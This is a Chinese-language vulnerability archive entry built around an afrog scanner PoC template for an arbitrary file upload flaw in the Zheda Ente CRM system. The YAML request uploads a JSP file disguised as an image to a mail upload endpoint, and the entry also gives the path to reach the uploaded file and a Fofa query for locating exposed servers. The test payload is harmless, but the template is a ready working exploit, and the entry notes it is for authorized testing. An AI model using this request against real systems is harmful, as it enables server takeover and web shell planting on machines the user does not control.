---
title: 'zheda-ente-customer-resource-management-system-fileupload: 浙大恩特客户资源管理系统任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 浙大恩特
product: 浙大恩特客户资源管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zheda-ente-customer-resource-management-system-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/F1WKJrOOa2lDjS8dkd5Y39LOXJkoAyihdAlQRYtEiEeT55uIVihHQVAGjPFkzs00_rXR_rO0zrz5hz-h3npjTWw9GY8jxyXpQkZfgir3ZV23xX8mYIRQFKvwSmuI9bLR_iySxCNU-qfBTdbzSXdRyc7PyujKvGXQJU-PXXD_TK7ziXSBHo32O5XXRzk
references:
- https://stack.chaitin.com/techblog/detail/178
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcrmbasicaction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2024-7490.html
- https://developer.aliyun.com/article/1376004
- https://www.mhtsec.com/229/
- https://cn-sec.com/archives/3767453.html
- https://cn-sec.com/archives/2196260.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://gist.github.com/akkuman/61d9c82ba250c83f05e1b1c9d35e27be
---

# zheda-ente-customer-resource-management-system-fileupload: 浙大恩特客户资源管理系统任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/F1WKJrOOa2lDjS8dkd5Y39LOXJkoAyihdAlQRYtEiEeT55uIVihHQVAGjPFkzs00_rXR_rO0zrz5hz-h3npjTWw9GY8jxyXpQkZfgir3ZV23xX8mYIRQFKvwSmuI9bLR_iySxCNU-qfBTdbzSXdRyc7PyujKvGXQJU-PXXD_TK7ziXSBHo32O5XXRzk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：浙大恩特客户资源管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

浙大恩特客户资源管理系统存在任意文件上传漏洞，攻击者通过漏洞可以上传恶意文件，获取服务器权限。访问文件：http://x.x.x.x:82/enterdoc/EnterMail/20240226/1/1357294.jspFofa：app="浙大恩特客户资源管理系统"

## PoC

```yaml
id: zheda-ente-customer-resource-management-system-fileupload

info:
  name: 浙大恩特客户资源管理系统任意文件上传
  author: laohuan12138
  severity: critical
  verified: true
  description: |
    浙大恩特客户资源管理系统存在任意文件上传漏洞，攻击者通过漏洞可以上传恶意文件，获取服务器权限。
    访问文件：http://x.x.x.x:82/enterdoc/EnterMail/20240226/1/1357294.jsp
    Fofa：app="浙大恩特客户资源管理系统"
  reference:
    - https://xz.aliyun.com/t/13088
  tags: zheda,fileupload
  created: 2024/02/26

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: GET
      path: /entsoft/MailAction.entphone;.js?act=AppUpload&bodyID=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"1.png\"\r\n\
        Content-Type: image/jsp\r\n\
        \r\n\
        {{<%= (new java.util.Date()).toLocaleString()%>}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'path') && response.body.bcontains(b'AttName') && response.body.bcontains(b'上传成功')
    # 访问文件：http://x.x.x.x:82/enterdoc/EnterMail/20240226/1/1357294.jsp
expression: r0()
```

独立文件：[`pocs/2025/2025_zheda-ente-customer-resource-management-system-fileupload-浙大恩特客户资源管理系统任意文件上传.yaml`](../../pocs/2025/2025_zheda-ente-customer-resource-management-system-fileupload-浙大恩特客户资源管理系统任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zheda-ente-customer-resource-management-system-fileupload.yaml
- https://stack.chaitin.com/techblog/detail/178
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcrmbasicaction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2024-7490.html
- https://developer.aliyun.com/article/1376004
- https://www.mhtsec.com/229/
- https://cn-sec.com/archives/3767453.html
- https://cn-sec.com/archives/2196260.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://gist.github.com/akkuman/61d9c82ba250c83f05e1b1c9d35e27be
